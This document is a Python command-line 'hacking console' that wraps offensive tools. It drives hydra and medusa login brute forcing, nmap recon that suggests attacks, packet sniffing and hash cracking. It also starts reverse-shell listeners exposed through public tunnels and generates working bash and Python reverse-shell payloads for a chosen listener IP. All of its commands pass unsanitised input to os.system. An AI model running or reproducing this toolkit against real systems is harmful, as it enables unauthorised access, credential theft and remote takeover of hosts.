import cmd
import os
import readline

networking_tools = """
================ BASIC NETWORKING =================
ping        - Check if a host is reachable
traceroute  - Show packet route to a host
ip          - Network interface management
ifconfig    - Display network interfaces
netstat     - Show network connections
ss          - Socket statistics
curl        - Send HTTP requests
wget        - Download files

================ NETWORK SCANNING =================
nmap        - Network discovery and port scanning
arp-scan    - Discover devices on LAN
fping       - Fast ICMP scanning
masscan     - Extremely fast port scanner

================ PACKET ANALYSIS =================
wireshark   - GUI packet analyzer
tcpdump     - CLI packet capture
tshark      - Terminal Wireshark
ngrep       - Network packet grep

================ SECURITY / PENTESTING ============
hydra       - Login brute force
medusa      - Parallel brute force
aircrack-ng - WiFi auditing
bettercap   - MITM framework
ettercap    - MITM tool
"""


class MyCLI(cmd.Cmd):
    prompt = ">> "
    intro = "Welcome to Cyb3r hacking console. Type help for commands."

    # -------------------------------------------------------
    # Utility
    # -------------------------------------------------------

    def check_tool(self, tool):
        """Check if a required tool is installed on the system."""
        if os.system(f"which {tool} > /dev/null 2>&1") != 0:
            print(f"[!] {tool} is not installed")
            return False
        return True

    # -------------------------------------------------------
    # MODULE LIST
    # -------------------------------------------------------

    def do_modules(self, line):
        """Show all available modules in the CLI."""

        print("""
Recon Modules:
 reconfull   - manual nmap scanning
 reconsmart  - smart scan with attack suggestions

Sniffing:
 sniff       - packet sniffing via tshark
 wireshark   - launch wireshark or CLI captures

Bruteforce:
 hydra       - ssh brute forcing
 medusa      - multi-protocol brute force
 cupp        - password list generator

Access:
 handler     - start listener or tunnel
 shell       - generate reverse shell payloads

Utilities:
 crack       - hash cracking with john/hashcat
 cmd         - interactive shell terminal
 exit        - exit the CLI
""")

    # -------------------------------------------------------
    # CUPP
    # -------------------------------------------------------

    def do_cupp(self, line):
        """Launch CUPP interactive password profiling tool."""

        if not self.check_tool("cupp"):
            return

        os.system("cupp -i")

    # -------------------------------------------------------
    # HYDRA
    # -------------------------------------------------------

    def do_hydra(self, line):
        """Run Hydra SSH brute force attack."""

        if not self.check_tool("hydra"):
            return

        pw_mode = input("Password list or [known]: ")

        if pw_mode == "known":
            password = input("Password: ")
            pop = f"-p {password}"
        else:
            password = input("Password list path: ")
            pop = f"-P {password}"

        target = input("Target IP: ")
        port = input("Port: ")

        user_mode = input("Username list or [known]: ")

        if user_mode == "known":
            username = input("Username: ")
            uop = f"-l {username}"
        else:
            username = input("Username list path: ")
            uop = f"-L {username}"

        cmdline = f"hydra {uop} {pop} -s {port} {target} ssh"

        print("\n[+] Running:", cmdline)
        os.system(cmdline)

    # -------------------------------------------------------
    # MEDUSA
    # -------------------------------------------------------

    def do_medusa(self, line):
        """Run Medusa multi-threaded login brute force."""

        if not self.check_tool("medusa"):
            return

        pw_mode = input("Password list or [known]: ")

        if pw_mode == "known":
            password = input("Password: ")
            pop = f"-p {password}"
        else:
            password = input("Password list path: ")
            pop = f"-P {password}"

        target = input("Target IP: ")
        service = input("Service (ssh, ftp, etc): ")
        port = input("Port: ")

        user_mode = input("Username list or [known]: ")

        if user_mode == "known":
            username = input("Username: ")
            uop = f"-u {username}"
        else:
            username = input("Username list path: ")
            uop = f"-U {username}"

        cmdline = f"medusa -h {target} -M {service} {uop} {username} {pop} -n {port}"

        print("\n[+] Running:", cmdline)
        os.system(cmdline)

    # -------------------------------------------------------
    # TERMINAL
    # -------------------------------------------------------

    def do_cmd(self, line):
        """Launch interactive system terminal."""

        print("\033[1;32mTerminal ready.\033[0m")
        print(
            "Type \033[1;36mtools\033[0m for tools or \033[1;31mexit\033[0m to quit.\n"
        )

        while True:
            try:
                command = input("\033[1;34muser@cli\033[0m:\033[1;33m~\033[0m$ ")

                if command.strip() == "":
                    continue

                if command == "tools":
                    print("\033[1;35m" + networking_tools + "\033[0m")
                    continue

                if command == "exit":
                    print("\033[1;31mExiting...\033[0m")
                    break

                os.system(command)

            except KeyboardInterrupt:
                print("\n\033[1;31mUse 'exit' to quit.\033[0m")

    # -------------------------------------------------------
    # HASH CRACKING
    # -------------------------------------------------------

    def detect_hash(self, hash_line):
        """Detect hash type based on prefix."""

        if hash_line.startswith("$y$"):
            return "yescrypt"

        if hash_line.startswith("$6$"):
            return "sha512"

        if hash_line.startswith("$5$"):
            return "sha256"

        if hash_line.startswith("$1$"):
            return "md5"

        return "unknown"

    def do_crack(self, line):
        """Crack password hashes using John or Hashcat."""

        args = line.split()

        if len(args) != 2:
            print("Usage: crack <hashfile> <wordlist>")
            return

        hashfile, wordlist = args

        with open(hashfile) as f:
            first_hash = f.readline().strip().split(":")[-1]

        hash_type = self.detect_hash(first_hash)

        if hash_type == "yescrypt":
            cmdline = f"john --format=yescrypt --wordlist={wordlist} {hashfile}"

        elif hash_type == "sha512":
            cmdline = f"hashcat -m 1800 -a 0 {hashfile} {wordlist}"

        elif hash_type == "sha256":
            cmdline = f"hashcat -m 7400 -a 0 {hashfile} {wordlist}"

        elif hash_type == "md5":
            cmdline = f"hashcat -m 500 -a 0 {hashfile} {wordlist}"

        else:
            print("Unknown hash")
            return

        print("[+] Running:", cmdline)
        os.system(cmdline)

    # -------------------------------------------------------
    # SNIFFER
    # -------------------------------------------------------

    def do_sniff(self, line):
        """Packet sniffing using tshark."""

        if not self.check_tool("tshark"):
            return

        print("""
1 List interfaces
2 Capture traffic
3 DNS requests
4 HTTP traffic
5 Detect devices
""")

        option = input("> ")

        if option == "1":
            os.system("tshark -D")
            return

        interface = input("Interface: ")

        filters = {
            "2": "",
            "3": "dns",
            "4": "http",
            "5": "arp",
        }

        if option not in filters:
            print("Invalid option")
            return

        if filters[option] == "":
            cmdline = f"tshark -i {interface}"
        else:
            cmdline = f"tshark -i {interface} -Y {filters[option]}"

        os.system(cmdline)

    # -------------------------------------------------------
    # WIRESHARK
    # -------------------------------------------------------

    def do_wireshark(self, line):
        """Launch Wireshark GUI or tshark capture."""

        print("""
1 Launch Wireshark GUI
2 List interfaces
3 CLI capture
4 DNS capture
""")

        option = input("> ")

        if option == "1":
            os.system("wireshark &")

        elif option == "2":
            os.system("ip a")

        elif option == "3":
            interface = input("Interface: ")
            os.system(f"tshark -i {interface}")

        elif option == "4":
            interface = input("Interface: ")
            os.system(f"tshark -i {interface} -Y dns")

    # -------------------------------------------------------
    # RECON
    # -------------------------------------------------------

    def do_reconfull(self, line):
        """Run manual Nmap reconnaissance scan."""

        target = input("Target IP: ")

        print("""
1 Quick scan
2 Service detection
3 Full scan
""")

        option = input("> ")

        if option == "1":
            os.system(f"nmap -T4 {target}")

        elif option == "2":
            os.system(f"nmap -sC -sV {target}")

        elif option == "3":
            os.system(f"nmap -A -T4 {target}")

    def do_reconsmart(self, line):
        """Run Nmap scan and suggest attacks."""

        target = input("Target IP: ")

        if not self.check_tool("nmap"):
            return

        scan_file = "recon_scan.txt"

        os.system(f"nmap -sC -sV {target} -oN {scan_file}")

        with open(scan_file) as f:
            data = f.read()

        print("\nSuggested attacks:\n")

        if "22/tcp" in data:
            print("hydra ssh")

        if "21/tcp" in data:
            print("hydra ftp")

        if "80/tcp" in data:
            print("nikto web scan")

        if "445/tcp" in data:
            print("medusa smb")


    # -------------------------------------------------------
    # DEVICE SCAN
    # -------------------------------------------------------

    def do_devices(self, line):
        """Detect devices on network (nmap + arp scan)"""

        print("\n=== DEVICE DISCOVERY ===\n")

        network = input("Network (ex: 192.168.1.0/24): ")

        print("\n1 Quick scan (nmap)")
        print("2 Detailed scan (arp-scan)")

        option = input("> ")

        if option == "1":

            if not self.check_tool("nmap"):
                return

            cmdline = f"nmap -sn {network}"

        elif option == "2":

            if not self.check_tool("arp-scan"):
                print("[!] arp-scan not installed, falling back to nmap")
                cmdline = f"nmap -sn {network}"
            else:
                interface = input("Interface (ex: wlan0): ")
                cmdline = f"sudo arp-scan --interface={interface} --localnet"

        else:
            print("Invalid option")
            return

        print("\n[+] Running:", cmdline)
        print()

        os.system(cmdline)


    # -------------------------------------------------------
    # HANDLER
    # -------------------------------------------------------

    def do_handler(self, line):
        """Start reverse shell listener or tunnel."""

        port = input("Listener port: ")

        print("""
1 Netcat listener
2 Ngrok tunnel
3 Cloudflare tunnel
4 Serveo SSH tunnel
""")

        option = input("> ")

        if option == "1":
            os.system(f"nc -lvnp {port}")

        elif option == "2":
            os.system(f"ngrok tcp {port}")

        elif option == "3":
            os.system(f"cloudflared tunnel --url tcp://localhost:{port}")

        elif option == "4":
            os.system(f"ssh -R {port}:localhost:{port} serveo.net")

    # -------------------------------------------------------
    # PAYLOAD GENERATOR
    # -------------------------------------------------------

    def do_shell(self, line):
        """Generate reverse shell payloads."""

        print("\n=== Payload Generator ===\n")

        os_type = input("Target OS (windows/linux): ")

        ip = input("Listener IP: ")
        port = input("Port: ")

        if os_type == "linux":
            print(f"""
bash payload:
bash -i >& /dev/tcp/{ip}/{port} 0>&1

python payload:
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("{ip}",{port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
""")

        elif os_type == "windows":
            print(f"""
python payload:
python -c "import socket,subprocess,os;s=socket.socket();s.connect(('{ip}',{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['cmd.exe'])"

powershell payload:
powershell reverse shell using TCPClient
""")

    # -------------------------------------------------------

    def do_exit(self, line):
        """Exit the CLI."""
        return True


if __name__ == "__main__":
    readline.parse_and_bind("tab: complete")

    while True:
        try:
            MyCLI().cmdloop()
            break
        except KeyboardInterrupt:
            print("\n\033[1;31mUse 'exit' to quit.\033[0m")
